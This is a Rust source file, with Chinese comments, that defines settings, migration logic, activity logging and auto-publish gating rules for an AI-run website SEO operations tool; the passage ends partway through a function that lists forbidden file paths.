//! 托管运营（第 5 档「全托管」）：托管方案、全局设置、动态记录、每日摘要。
//!
//! 一个「托管方案」管一个或多个站点，各自有一套规则（模型、新页面发布方式、每日上限、模型用量）；
//! 一个站点最多属于一个方案，方案里的每个站点还能单独启用 / 停止。全局只剩总暂停和日报。
//! 运行逻辑在 site_runner（计划 / 执行 / 上线后检查 / 自动回滚），这里只放共享的状态与判定。

use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

#[derive(Clone, Serialize, Deserialize, Debug, PartialEq)]
pub struct ManagedConfig {
    /// 总开关：暂停后所有托管站点都不再自动运行（进行中的那一个跑完为止）。
    #[serde(default)]
    pub paused: bool,
    /// 主模型（运营人员选）。
    #[serde(default = "default_brain")]
    pub brain: String,
    #[serde(default)]
    pub model: String,
    /// 备用模型：主模型这一轮失败（额度用完、限流、不可用）时自动换它重跑一次。空＝不用备用。
    #[serde(default)]
    pub fallback_brain: String,
    #[serde(default)]
    pub fallback_model: String,
    /// 新写的整篇内容（新页面）：auto 自动发布 | review 人审人发（运营人员审核后再发布）。
    #[serde(default = "default_review")]
    pub new_content: String,
    /// 每个站点每天最多自动上线几条。
    #[serde(default = "default_daily")]
    pub daily_changes: u32,
    /// 每个站点每周的模型用量上限（token，0＝不限）。
    #[serde(default = "default_tokens")]
    pub tokens_per_week: u64,
    /// 每日摘要（系统通知 + 存一份报告）。
    #[serde(default = "yes")]
    pub digest: bool,
    /// 几点之后发当天的摘要（本地时间，0–23）。
    #[serde(default = "default_hour")]
    pub digest_hour: u8,
    #[serde(default)]
    pub last_digest: String,
    /// 调度同时最多起几个重作业（要构建站点或跑 AI 的）。0＝按这台电脑的核数和内存自动算，见 site_runner::parallel_jobs
    #[serde(default)]
    pub parallel_jobs: u32,
    /// 托管的 AI 回合同时最多跑几个（所有站点合计）。0＝1 个。订阅额度按总量算，并行跑只会把一天的用量挤进同一个 5 小时窗口
    #[serde(default)]
    pub ai_parallel: u32,
    /// 托管每 5 小时最多开几轮 AI（一轮＝一条 AI 会话：交给 AI 改一条、修一次构建、制定一次计划；所有站点合计，
    /// 你手动点的照样跑、但也算进去）。到数了自动的就等窗口滚过去再接着做，余下的订阅额度留给你自己用。0＝不限
    #[serde(default = "default_ai_window")]
    pub ai_per_window: u32,
    /// 自动托管为手动使用预留的订阅百分比，0 表示关闭。
    #[serde(default)]
    pub subscription_reserve: u32,
    /// 运营时段「起-止」（本地整点，如 "0-8"、"22-6"）：每个站点的体检、扫描、计划固定在这段里的某个时刻，各站错开。空＝全天
    #[serde(default)]
    pub ops_hours: String,
    /// 页面保护：标题隔多久才能再改、哪些页面不乱动标题（见 page_guard）
    #[serde(default)]
    pub page_rules: crate::page_guard::Rules,
    /// 托管方案。上面的 brain / model / new_content / daily_changes / tokens_per_week 是老版本的全局规则，
    /// 只用于迁移和新建方案时的默认值。
    #[serde(default)]
    pub groups: Vec<ManagedGroup>,
    /// 已把老的第 1–4 档站点归进托管方案（只做一次）。
    #[serde(default)]
    pub levels_migrated: bool,
}

fn default_brain() -> String {
    "claude".into()
}
fn default_review() -> String {
    "review".into()
}
fn default_daily() -> u32 {
    3
}
fn default_cadence() -> String {
    "daily".into()
}
fn default_cadence_day() -> u32 {
    1
}
fn default_cadence_every() -> u32 {
    1
}
/// 老方案换算：每轮条数取原来「每天自动上线上限」和原来每轮 3 条里较小的（0 也按 1 算）
pub const DEFAULT_PER_ROUND: u32 = 3;
fn default_tokens() -> u64 {
    2_000_000
}
fn yes() -> bool {
    true
}
fn default_ai_window() -> u32 {
    20
}
fn default_hour() -> u8 {
    9
}

/// 托管方案：一组站点 + 这组站点的托管规则。
#[derive(Clone, Serialize, Deserialize, Debug, PartialEq)]
pub struct ManagedGroup {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub sites: Vec<String>,
    /// 方案里单独停止托管的站点（还在方案里，规则保留，只是不自动运行）。
    #[serde(default)]
    pub stopped: Vec<String>,
    /// 整个方案暂停。
    #[serde(default)]
    pub paused: bool,
    /// AI 自主程度：suggest 只出建议（不动代码）| review 改好等你确认 | auto 全自动（按发布规则自动上线）。
    #[serde(default = "default_autonomy")]
    pub autonomy: String,
    #[serde(default = "default_brain")]
    pub brain: String,
    #[serde(default)]
    pub model: String,
    #[serde(default)]
    pub fallback_brain: String,
    #[serde(default)]
    pub fallback_model: String,
    /// 主模型 / 备用模型的推理强度（空＝跟随模型默认；API 模型带 api: 前缀，和对话里一样）
    #[serde(default)]
    pub effort: String,
    #[serde(default)]
    pub fallback_effort: String,
    #[serde(default = "default_review")]
    pub new_content: String,
    /// 老版本的「每站每天自动上线上限」：已经不用了，只在老方案第一次读进来时换算成「每轮最多改几条」。
    #[serde(default = "default_daily")]
    pub daily_changes: u32,
    /// 运营节奏：多久跑一轮——每 cadence_every 天（daily）或每 cadence_every 周（weekly，在 cadence_day 那天；1＝周一 … 7＝周日）。
    /// 一轮＝拉数据 → 挑最值得做的几条 → 交给 AI 改 → 检查通过的按规则上线。体检不花 AI 的钱，照样每天做。
    #[serde(default = "default_cadence")]
    pub cadence: String,
    #[serde(default = "default_cadence_day")]
    pub cadence_day: u32,
    /// 每几天 / 每几周跑一轮（单位看 cadence）：1＝每天 / 每周。
    #[serde(default = "default_cadence_every")]
    pub cadence_every: u32,
    /// 每轮最多改几条（只管托管自己跑；你手动交给 AI 的不受它限制）。0＝老方案还没换算过，读进来时补上。
    #[serde(default)]
    pub per_round: u32,
    #[serde(default = "default_tokens")]
    pub tokens_per_week: u64,
    /// 运营目标：一两句话，写进每次计划和改动的指令里。
    #[serde(default)]
    pub goal: String,
    /// 允许的动作（改动类型）：meta / content / internal_links / new_content / technical。健康巡查始终开启。
    #[serde(default = "all_actions")]
    pub actions: Vec<String>,
    /// 内容准则：运营人员写的写作规则（语言、语气、结构、长度、禁区……），原样交给 AI。空＝不额外约束。
    #[serde(default)]
    pub guidelines: String,
    /// 选题清单：一行一个关键词 / 主题，新内容优先从这里选；没有数据的新站主要靠它。
    #[serde(default)]
    pub topics: String,
    /// 新页面正文下限（字，汉字按字、其它按词）：低于它不自动上线，转给运营人员判断。0＝不检查。
    #[serde(default = "default_min_page")]
    pub min_page_chars: u32,
    /// 单次替换 / 删掉已有内容的行数上限：超过不自动上线。None＝跟着拦截等级（标准 400、放开 1500），0＝不限。
    #[serde(default)]
    pub max_changed_lines: Option<u32>,
    /// 衡量标准（效果复盘看什么）：clicks / ctr / impressions / position / conversions / health。
    #[serde(default = "default_metric")]
    pub metric: String,
    /// 代码改动（很多站点的文章、页面写在代码里）：review＝留给你确认；small＝小改动自动上线；all＝都自动上线。
    /// 依赖、构建 / 部署配置、Worker / 服务端、读环境变量或调外部服务的代码，任何一档都不自动上线。
    #[serde(default = "default_code")]
    pub code_changes: String,
    /// 拦截等级：strict 稳妥 | standard 标准 | open 放开（见 `TIERS`）。代码改动跟着它走（稳妥＝留给你确认，其它＝都自动），
    /// 老方案没有这项，读进来时按 code_changes 换算。
    #[serde(default)]
    pub strictness: String,
    /// 在被拦下的卡片上点了「这类以后不拦」的拦截类型（见 `BLOCK_KINDS`），只对这个方案生效。
    #[serde(default)]
    pub allow_kinds: Vec<String>,
    /// 自动上线前用判断模型（Jev）做内容质检；接上 TypeSafe 才生效，见 jev_checks
    #[serde(default = "yes")]
    pub jev_gate: bool,
    /// 质检没过时，先把原因交回给 AI 在同一分支上重写一次，再检查一遍；还不过才留给你确认
    #[serde(default = "yes")]
    pub jev_rewrite: bool,
    /// 判断模型认为和站点定位基本无关的搜索词，扫描时不交给 AI 处理（看板里照样列出）
    #[serde(default = "yes")]
    pub skip_offtopic: bool,
    #[serde(default)]
    pub created_at: u64,
}

fn default_code() -> String {
    "all".into()
}
pub const CODE_CHANGES: &[&str] = &["all", "small", "review"];

/// 拦截等级：稳妥（代码改动、推荐内容一碰就留给你）| 标准（推荐链接和邀请码真变了才拦）| 放开（只拦改坏了测不出来、回滚不了的）。
/// 不管哪一档都不放行的：依赖、构建 / 部署配置、脚本、Worker / Functions / API 路由、删文件、调外部服务或执行命令、
/// 站点被标成危险网站、构建没过；上线后验收没过照样自动回滚。
pub const TIERS: &[&str] = &["strict", "standard", "open"];
/// 可以在被拦下的卡片上点「这类以后不拦」的拦截类型。没列在这里的（依赖 / 配置 / 服务端代码、删文件、调外部服务……）不能放行。
pub const BLOCK_KINDS: &[&str] = &["money", "html", "env", "package", "size", "leak", "thin", "orphan", "jev"];
pub fn block_kind_label(k: &str) -> &'static str {
    match k {
        "money" => "推荐链接、邀请码变动",
        "html" => "直接插入 HTML",
        "env" => "读环境变量",
        "package" => "引入外部包",
        "size" => "大段替换已有内容",
        "leak" => "正文里像有内部说明或占位",
        "thin" => "新页面正文偏短",
        "orphan" => "新页面没有站内链接",
        "jev" => "内容质检没过",
        _ => "其它",
    }
}
/// 「放开」档默认就不拦的类型
// env 不在里面：读环境变量的代码可能把密钥渲染进公开页面，验收测不出来、回滚也收不回，任何等级都要人看
const OPEN_LETS: &[&str] = &["html", "package", "orphan", "jev"];

/// 一条不能自动上线的原因；kind 是 `BLOCK_KINDS` 里的一种，空＝不能放行。
#[derive(Clone, Debug, PartialEq)]
pub struct Block {
    pub kind: &'static str,
    pub text: String,
    /// 轻重，给 gate 用；原来的判定（「稳妥」档）不看，有一条就等人
    pub weight: Weight,
}

/// 新判定（gate）里这条原因的轻重
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Weight {
    /// 难挽回：等人确认
    Ask,
    /// 看构建出来的网页就知道有没有事；没有网页可比时等人
    Page,
    /// 只记一笔
    Note,
    /// 推荐内容：gate 自己重新算
    Money,
}
fn block(kind: &'static str, text: String) -> Block {
    Block { kind, text, weight: if kind == "money" { Weight::Money } else { Weight::Note } }
}

/// 难挽回的（见 Weight::Ask）
fn ask(kind: &'static str, text: String) -> Block {
    Block { weight: Weight::Ask, ..block(kind, text) }
}

/// 自动上线判定用的方案规则（见 `ManagedGroup::rules`）。
pub struct Rules<'a> {
    pub tier: &'a str,
    /// review / small / all，见 ManagedGroup.code_changes
    pub code: &'a str,
    pub allow: &'a [String],
    pub new_content: bool,
    /// 新页面正文下限（字，0＝不检查）
    pub min_page: usize,
    /// 站点放行的「算网站内容的代码文件」，见 `listed`
    pub content_code: &'a [String],
    /// 改动前的站点里本来就有的推荐链接 / 码 / 字段（见 `added_money_atoms`）：再引用一次不算新增
    pub known: &'a [String],
    /// 构建时脚本自动重写的数据文件（文件名，见 `build_outputs`）：AI 跑构建时顺手提交进来的，不算 AI 的改动
    pub generated: &'a [String],
    /// 站点 package.json 里本来就有的依赖（包名）：代码里新 import 它们不算「引入外部包」
    pub deps: &'a [String],
    /// 构建和检查会跑到的脚本（文件名，见 `build_scripts`）；None＝读不到 package.json，scripts/ 下一律拦
    pub build_scripts: Option<&'a [String]>,
    /// 代码里引用翻译键的地方（键，调用片段），见 `key_uses`：翻译文字新加了具名占位符时，查每一处是不是都传了值
    pub key_uses: &'a [(String, String)],
    /// 删掉的推荐链接 / 码 / 字段里，改动后同一个文件里还有的（文件，推荐内容；见 `removed_money_atoms`）：只是少提了一次，不算删掉
    pub kept: &'a [(String, String)],
    /// 方案里设的替换行数上限，见 ManagedGroup.max_changed_lines
    pub max_lines: Option<u32>,
}
impl Rules<'_> {
    /// 这类原因按方案放行（点过「这类以后不拦」，或「放开」档默认不拦）
    pub fn lets(&self, kind: &str) -> bool {
        !kind.is_empty() && (self.allow.iter().any(|k| k == kind) || (self.tier == "open" && OPEN_LETS.contains(&kind)))
    }
    fn max_changed(&self) -> usize {
        if self.lets("size") {
            usize::MAX
        } else if let Some(n) = self.max_lines {
            if n == 0 { usize::MAX } else { n as usize }
        } else if self.tier == "open" {
            MAX_CHANGED_LINES_OPEN
        } else {
            MAX_CHANGED_LINES
        }
    }
}
/// 「小改动」的上限：代码文件改动的总行数和文件数。
pub const SMALL_CODE_LINES: usize = 80;
pub const SMALL_CODE_FILES: usize = 5;

fn default_autonomy() -> String {
    "auto".into()
}
pub const AUTONOMY: &[&str] = &["suggest", "review", "auto"];
pub fn autonomy_label(a: &str) -> &'static str {
    match a {
        "suggest" => "只出建议",
        "review" => "改好等你确认",
        _ => "全自动",
    }
}
/// 自主程度对应的执行档位（运行逻辑仍按档位走）：只出建议＝1，改好等你确认＝3，全自动＝5。
pub fn level_of(autonomy: &str) -> u8 {
    match autonomy {
        "suggest" => 1,
        "review" => 3,
        _ => 5,
    }
}

fn default_min_page() -> u32 {
    1500
}
fn default_metric() -> String {
    "clicks".into()
}
pub const METRICS: &[&str] = &["clicks", "ctr", "impressions", "position", "conversions", "health"];

pub const ACTIONS: &[&str] = &["meta", "content", "internal_links", "new_content", "technical"];
fn all_actions() -> Vec<String> {
    ACTIONS.iter().map(|s| s.to_string()).collect()
}
pub fn action_label(a: &str) -> &'static str {
    match a {
        "meta" => "改标题和描述",
        "content" => "改进已有页面内容",
        "internal_links" => "加站内链接",
        "new_content" => "写新页面",
        "technical" => "修技术问题",
        _ => "其它",
    }
}

impl ManagedGroup {
    /// 用全局设置里的旧规则做一个方案（迁移老数据 / 新建时的默认值）。
    pub fn from_legacy(c: &ManagedConfig, name: &str) -> Self {
        Self {
            id: String::new(),
            name: name.into(),
            sites: Vec::new(),
            stopped: Vec::new(),
            paused: false,
            autonomy: default_autonomy(),
            brain: c.brain.clone(),
            model: c.model.clone(),
            fallback_brain: c.fallback_brain.clone(),
            fallback_model: c.fallback_model.clone(),
            effort: String::new(),
            fallback_effort: String::new(),
            new_content: c.new_content.clone(),
            daily_changes: c.daily_changes,
            cadence: default_cadence(),
            cadence_day: default_cadence_day(),
            cadence_every: default_cadence_every(),
            per_round: c.daily_changes.clamp(1, DEFAULT_PER_ROUND),
            tokens_per_week: c.tokens_per_week,
            goal: String::new(),
            actions: all_actions(),
            guidelines: String::new(),
            topics: String::new(),
            metric: default_metric(),
            min_page_chars: default_min_page(),
            max_changed_lines: None,
            code_changes: default_code(),
            strictness: "standard".into(),
            allow_kinds: Vec::new(),
            jev_gate: true,
            jev_rewrite: true,
            skip_offtopic: true,
            created_at: 0,
        }
    }
    /// 拦截等级（老方案按代码改动设置换算：留给你确认 / 小改动＝稳妥，都自动＝标准）
    pub fn tier(&self) -> &str {
        match self.strictness.as_str() {
            t @ ("strict" | "standard" | "open") => t,
            _ if matches!(self.code_changes.as_str(), "review" | "small") => "strict",
            _ => "standard",
        }
    }
    pub fn rules<'a>(&'a self, content_code: &'a [String]) -> Rules<'a> {
        Rules { tier: self.tier(), code: &self.code_changes, allow: &self.allow_kinds, new_content: self.new_content == "auto", min_page: self.min_page_chars as usize, content_code, known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: self.max_changed_lines }
    }
    /// 保存前把等级落定：老方案补上等级，代码改动跟着等级走，放行清单只留认得的类型
    pub fn settle_tier(&mut self) {
        self.strictness = self.tier().to_string();
        self.code_changes = if self.strictness == "strict" { "review" } else { "all" }.into();
        self.allow_kinds.retain(|k| BLOCK_KINDS.contains(&k.as_str()));
        self.allow_kinds.sort();
        self.allow_kinds.dedup();
    }
    /// 等级收紧时（放开 → 标准 → 稳妥）清掉「这类以后不拦」的放行：那是在更宽的等级下点的，换成更严的等级就该重新把关
    pub fn tighten_from(&mut self, previous: &str) {
        let rank = |t: &str| TIERS.iter().position(|x| *x == t).unwrap_or(1);
        if rank(&self.strictness) < rank(previous) {
            self.allow_kinds.clear();
        }
    }
    pub fn allows(&self, change: &str) -> bool {
        // 计划里偶尔出现的细分类型（title / meta_description）都算「改标题和描述」
        let c = match change { "title" | "meta_description" => "meta", other => other };
        self.actions.iter().any(|a| a == c)
    }
    pub fn topic_list(&self) -> Vec<String> {
        self.topics.lines().map(|l| l.trim().trim_start_matches(['-', '*', '•']).trim().to_string()).filter(|l| !l.is_empty()).collect()
    }
    /// 写进 AI 指令的「这个方案的运营方式」：目标、允许的动作、选题、内容准则。全为空时返回空串。
    pub fn brief(&self) -> String {
        let mut out = String::new();
        if !self.goal.trim().is_empty() {
            out.push_str(&format!("【运营目标】\n{}\n\n", self.goal.trim()));
        }
        if self.min_page_chars > 0 {
            out.push_str(&format!(
                "【页面厚度】新页面正文不少于 {} 字（不算标题、导航和代码）；不同类型参考：完整教程 / 指南 2000–4000 字并配真实截图，对比 / 评测 2500 字以上并有对比表，单个问题解答 1200–2000 字，术语 / 概念解释 800–1500 字。长度跟着把问题讲完整走，不为凑字数加内容；撑不起的选题换掉或并进已有页面。英文等不用汉字的语种按词算，下限约 {} 词。\n\n",
                self.min_page_chars,
                word_floor(self.min_page_chars as usize)
            ));
        }
        let allowed: Vec<&str> = ACTIONS.iter().filter(|a| self.allows(a)).map(|a| action_label(a)).collect();
        let denied: Vec<&str> = ACTIONS.iter().filter(|a| !self.allows(a)).map(|a| action_label(a)).collect();
        out.push_str(&format!("【允许的动作】{}{}\n\n", allowed.join("、"), if denied.is_empty() { String::new() } else { format!("（不要做：{}）", denied.join("、")) }));
        out.push_str(&match self.code_changes.as_str() {
            "review" => "【代码改动】能用站点现有的数据字段和组件做到，就只改内容和数据；需要改模板、组件或其它代码时可以改，但这类改动要运营人员确认后才上线，改动越小越好。\n\n".to_string(),
            "all" | "" => "【代码改动】文章和页面写在代码里时，可以直接改模板、组件和站点代码来完成任务，改动要集中。不要加依赖、改构建 / 部署配置、改 Worker / 服务端代码，也不要读环境变量或调用外部服务——这些不会自动上线。\n\n".to_string(),
            _ => format!("【代码改动】文章和页面写在代码里时，可以改模板、组件和站点代码来完成任务，但要小而集中：代码文件合计不超过 {SMALL_CODE_LINES} 行、{SMALL_CODE_FILES} 个文件（文章正文这类数据不算），超过就留给运营人员确认。不要加依赖、改构建 / 部署配置、改 Worker / 服务端代码，也不要读环境变量或调用外部服务——这些不会自动上线。\n\n"),
        });
        let topics = self.topic_list();
        if !topics.is_empty() {
            out.push_str(&format!("【选题清单】新内容优先从这里选（已经有页面覆盖的跳过）：\n{}\n\n", topics.iter().map(|t| format!("- {t}")).collect::<Vec<_>>().join("\n")));
        }
        if !self.guidelines.trim().is_empty() {
            out.push_str(&format!("【内容准则】（运营人员制定，写作和修改都必须遵守）\n{}\n\n", self.guidelines.trim()));
        }
        out
    }
    /// 这个站点现在该不该自动运行（方案暂停或站点单独停止都不跑）。
    pub fn active_for(&self, site_id: &str) -> bool {
        !self.paused && !self.stopped.iter().any(|x| x == site_id)
    }
}

impl ManagedConfig {
    pub fn group_of(&self, site_id: &str) -> Option<&ManagedGroup> {
        self.groups.iter().find(|g| g.sites.iter().any(|x| x == site_id))
    }
    /// 站点用的托管规则：所在方案的；不在任何方案里（老数据还没迁移）就用全局旧规则。
    pub fn rules_for(&self, site_id: &str) -> ManagedGroup {
        self.group_of(site_id).cloned().unwrap_or_else(|| ManagedGroup::from_legacy(self, "默认方案"))
    }
}

impl Default for ManagedConfig {
    fn default() -> Self {
        serde_json::from_str("{}").unwrap()
    }
}

fn dir(data_dir: &Path) -> PathBuf {
    data_dir.join("managed")
}

pub fn load(data_dir: &Path) -> ManagedConfig {
    let mut c: ManagedConfig = crate::store_file::read_or_quarantine(&dir(data_dir).join("config.json"));
    // 老方案没有「每轮最多改几条」：按原来的每天上线上限换算（和原来每轮 3 条取小）
    for g in &mut c.groups {
        if g.per_round == 0 {
            g.per_round = g.daily_changes.clamp(1, DEFAULT_PER_ROUND);
        }
        if g.strictness.is_empty() {
            g.settle_tier();
        }
    }
    c
}

static CONFIG_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

pub fn save(data_dir: &Path, c: &ManagedConfig) -> Result<(), String> {
    let _g = CONFIG_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    save_unlocked(data_dir, c)
}

fn save_unlocked(data_dir: &Path, c: &ManagedConfig) -> Result<(), String> {
    let d = dir(data_dir);
    std::fs::create_dir_all(&d).map_err(|e| e.to_string())?;
    let raw = serde_json::to_vec_pretty(c).map_err(|e| e.to_string())?;
    // 临时文件名带随机串：几个作业同时写不会互相截断
    let tmp = d.join(format!("config.json.{}.tmp", uuid::Uuid::new_v4().simple()));
    std::fs::write(&tmp, raw).map_err(|e| e.to_string())?;
    std::fs::rename(&tmp, d.join("config.json")).map_err(|e| e.to_string())
}

/// 读 → 改 → 写一气呵成（加锁）：作业里改方案（暂停站点、记日报时间）用这个，别和界面上的保存互相覆盖
pub fn modify(data_dir: &Path, f: impl FnOnce(&mut ManagedConfig)) -> Result<ManagedConfig, String> {
    let _g = CONFIG_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let mut c = load(data_dir);
    f(&mut c);
    save_unlocked(data_dir, &c)?;
    Ok(c)
}

/// 老站点迁移（只做一次）：第 1–4 档、不在任何方案里的站点按档位和模型归进方案，
/// 模型和每周模型用量沿用站点原来的设置。返回 (站点 id, 归进的方案 id) 列表。
pub fn migrate_levels(c: &mut ManagedConfig, sites: &[crate::sites::Site]) -> Vec<(String, String)> {
    if c.levels_migrated {
        return Vec::new();
    }
    c.levels_migrated = true;
    let mut out = Vec::new();
    let todo: Vec<&crate::sites::Site> = sites.iter().filter(|s| s.ops.level < 5 && c.group_of(&s.id).is_none()).collect();
    for s in todo {
        let autonomy = match s.ops.level { 1 | 2 => "suggest", 3 => "review", _ => "auto" };
        let model = if s.ops.brain == "codex" { ("claude".to_string(), String::new()) } else { (s.ops.brain.clone(), s.ops.model.clone()) };
        let base = autonomy_label(autonomy).to_string();
        let found = c.groups.iter().position(|g| g.autonomy == autonomy && g.brain == model.0 && g.model == model.1 && g.name.starts_with(&base));
        let i = match found {
            Some(i) => i,
            None => {
                let mut g = ManagedGroup::from_legacy(c, &base);
                g.id = uuid::Uuid::new_v4().to_string();
                g.created_at = crate::now_secs();
                g.autonomy = autonomy.into();
                g.brain = model.0.clone();
                g.model = model.1.clone();
                g.fallback_brain.clear();
                g.fallback_model.clear();
                g.tokens_per_week = s.ops.budget.tokens_per_week;
                if c.groups.iter().any(|x| x.name == g.name) {
                    g.name = format!("{base} · {}", if model.1.is_empty() { &model.0 } else { &model.1 });
                }
                if autonomy == "auto" {
                    // 第 4 档：只把白名单里的改动自动上线，新页面人审人发
                    let mut acts: Vec<String> = s.ops.whitelist.iter().filter_map(|w| match w.as_str() { "title" | "meta_description" => Some("meta"), "internal_links" => Some("internal_links"), "sitemap" => Some("technical"), _ => None }).map(str::to_string).collect();
                    acts.sort();
                    acts.dedup();
                    g.actions = if acts.is_empty() { vec!["meta".into()] } else { acts };
                    g.new_content = "review".into();
                }
                c.groups.push(g);
                c.groups.len() - 1
            }
        };
        c.groups[i].sites.push(s.id.clone());
        c.groups[i].tokens_per_week = c.groups[i].tokens_per_week.max(s.ops.budget.tokens_per_week);
        out.push((s.id.clone(), c.groups[i].id.clone()));
    }
    out
}

pub fn validate_group(g: &ManagedGroup) -> Result<(), String> {
    if g.name.trim().is_empty() {
        return Err("给这个托管方案起个名字".into());
    }
    if g.name.chars().count() > 40 {
        return Err("方案名太长了".into());
    }
    // Codex 可以用：它没有逐条确认的钩子，托管时 Pilot 把它关在工作文件夹里并断网运行（见 agent::codex_sandbox_for），
    // 编辑器里选它会先警告
    if g.brain.is_empty() {
        return Err("请选择主模型".into());
    }
    if !g.fallback_brain.is_empty() && g.fallback_brain == g.brain && g.fallback_model == g.model {
        return Err("备用模型和主模型一样，起不到备用的作用".into());
    }
    if !matches!(g.new_content.as_str(), "auto" | "review") {
        return Err("新内容发布方式只能是自动发布或审核后发布".into());
    }
    if !CODE_CHANGES.contains(&g.code_changes.as_str()) {
        return Err(format!("未知的代码改动设置：{}", g.code_changes));
    }
    if !g.strictness.is_empty() && !TIERS.contains(&g.strictness.as_str()) {
        return Err(format!("未知的拦截等级：{}", g.strictness));
    }
    if g.daily_changes > 50 {
        return Err("每天最多自动上线的条数超出范围（0–50）".into());
    }
    if !matches!(g.cadence.as_str(), "daily" | "weekly") || !(1..=7).contains(&g.cadence_day) {
        return Err("运营节奏只能是每几天，或每几周选一天".into());
    }
    if g.cadence == "daily" && !(1..=30).contains(&g.cadence_every) {
        return Err("每几天跑一轮超出范围（1–30 天）".into());
    }
    if g.cadence == "weekly" && !(1..=8).contains(&g.cadence_every) {
        return Err("每几周跑一轮超出范围（1–8 周）".into());
    }
    if !(1..=20).contains(&g.per_round) {
        return Err("每轮最多改的条数超出范围（1–20）".into());
    }
    if !METRICS.contains(&g.metric.as_str()) {
        return Err(format!("未知的衡量标准：{}", g.metric));
    }
    if !AUTONOMY.contains(&g.autonomy.as_str()) {
        return Err(format!("未知的自主程度：{}", g.autonomy));
    }
    if g.min_page_chars > 10000 {
        return Err("新页面正文下限超出范围（0–10000 字）".into());
    }
    if g.max_changed_lines.is_some_and(|n| n > 100_000) {
        return Err("单次替换上限超出范围（0–100000 行，0＝不限）".into());
    }
    if g.actions.is_empty() {
        return Err("至少允许一种动作，否则托管什么也不会做".into());
    }
    if let Some(a) = g.actions.iter().find(|a| !ACTIONS.contains(&a.as_str())) {
        return Err(format!("未知的动作：{a}"));
    }
    if g.guidelines.chars().count() > 8000 || g.topics.chars().count() > 8000 || g.goal.chars().count() > 500 {
        return Err("目标 / 内容准则 / 选题清单太长了".into());
    }
    Ok(())
}

/// 老数据迁移：已经是第 5 档、但不在任何方案里的站点，放进一个「默认方案」（沿用旧的全局规则）。
/// 返回是否改动了配置。
pub fn adopt_orphans(c: &mut ManagedConfig, managed_sites: &[String]) -> bool {
    let orphans: Vec<String> = managed_sites.iter().filter(|id| c.group_of(id).is_none()).cloned().collect();
    if orphans.is_empty() {
        return false;
    }
    let mut g = ManagedGroup::from_legacy(c, "默认方案");
    g.id = uuid::Uuid::new_v4().to_string();
    g.created_at = crate::now_secs();
    g.sites = orphans;
    c.groups.push(g);
    true
}


// ---------------------------------------------------------------------------
// 动态（所有托管站点的时间线）
// ---------------------------------------------------------------------------

#[derive(Clone, Serialize, Deserialize, Debug, Default)]
pub struct Activity {
    pub ts: u64,
    pub site_id: String,
    pub site_name: String,
    /// planned | shipped | proposed | rolled_back | failed | watch_ok | watch_failed | budget | fallback | digest
    pub kind: String,
    pub title: String,
    #[serde(default)]
    pub detail: String,
    #[serde(default)]
    pub item_id: String,
    /// 关联改动的动作类型和来源（见 Opportunity.change / source），动态里显示「为什么做」。
    #[serde(default)]
    pub change: String,
    #[serde(default)]
    pub source: String,
}

static LOG_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// 动态最多留这么多条：文件超过两倍就只留最新的这些（界面一次最多也只看 2000 条）。
const ACTIVITY_KEEP: usize = 2000;
/// 文件小于这个字节数时不用数行（一条动态几百字节，远不到 2 × ACTIVITY_KEEP 条）。
const ACTIVITY_CHECK_BYTES: u64 = 512 * 1024;

fn activity_path(data_dir: &Path) -> PathBuf {
    dir(data_dir).join("activity.jsonl")
}

pub fn log(data_dir: &Path, a: Activity) {
    let _g = LOG_LOCK.lock().unwrap();
    let d = dir(data_dir);
    let _ = std::fs::create_dir_all(&d);
    let p = activity_path(data_dir);
    if let Ok(line) = serde_json::to_string(&a) {
        use std::io::Write;
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&p) {
            let _ = writeln!(f, "{line}");
        }
    }
    // 只追加的话文件会一直长，每次读动态都要整个解析一遍：长过头就只留最新的一段
    if std::fs::metadata(&p).map(|m| m.len() > ACTIVITY_CHECK_BYTES).unwrap_or(false) {
        if let Ok(text) = std::fs::read_to_string(&p) {
            let _ = rotate_activity(&p, &text, ACTIVITY_KEEP);
        }
    }
}

/// 超过 2 × keep 行就只留最新的 keep 行（先写临时文件再改名）。返回有没有改写。
fn rotate_activity(p: &Path, text: &str, keep: usize) -> Result<bool, String> {
    let lines: Vec<&str> = text.lines().filter(|l| !l.trim().is_empty()).collect();
    if lines.len() <= keep * 2 {
        return Ok(false);
    }
    let mut out = lines[lines.len() - keep..].join("\n");
    out.push('\n');
    crate::sites::write_atomic(p, out.as_bytes())?;
    Ok(true)
}

/// 最近的动态（新的在前）。只读文件尾部：一条动态几百字节，按 limit 估算要读多少，不整个文件读进来解析。
pub fn activity(data_dir: &Path, limit: usize) -> Vec<Activity> {
    use std::io::{Read, Seek, SeekFrom};
    let Ok(mut f) = std::fs::File::open(activity_path(data_dir)) else {
        return Vec::new();
    };
    let len = f.metadata().map(|m| m.len()).unwrap_or(0);
    // 每条按 2KB 估（实际大多几百字节），不够再整个读
    let want = (limit as u64).saturating_mul(2048).max(64 * 1024);
    let mut text = String::new();
    let tail_only = len > want;
    if tail_only && f.seek(SeekFrom::Start(len - want)).is_err() {
        return Vec::new();
    }
    if f.read_to_string(&mut text).is_err() {
        // 从中间切进去可能切在多字节字符里，读不成就整个读
        text.clear();
        if f.seek(SeekFrom::Start(0)).is_err() || f.read_to_string(&mut text).is_err() {
            return Vec::new();
        }
    } else if tail_only {
        // 第一行多半是半截，丢掉
        text = text.split_once('\n').map(|(_, rest)| rest.to_string()).unwrap_or_default();
    }
    text.lines().rev().filter_map(|l| serde_json::from_str(l).ok()).take(limit).collect()
}

pub fn digests_dir(data_dir: &Path) -> PathBuf {
    dir(data_dir).join("digests")
}

// ---------------------------------------------------------------------------
// 全托管的自动上线判定（比第 4 档白名单宽，但有硬边界）
// ---------------------------------------------------------------------------


/// 任何代码设置下都不自动改的文件：依赖、构建 / 部署配置、CI、Worker / 函数 / 服务端、脚本、密钥配置，
/// 以及站点代码以外的后端语言。后端目录里的页面模板和测试文件除外（见 `backend_template_or_test`）。
/// 托管平台的跳转文件 `_redirects` 不在这里：按每条规则的内容判（见 `redirect_rules`）。
pub fn hard_forbidden(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
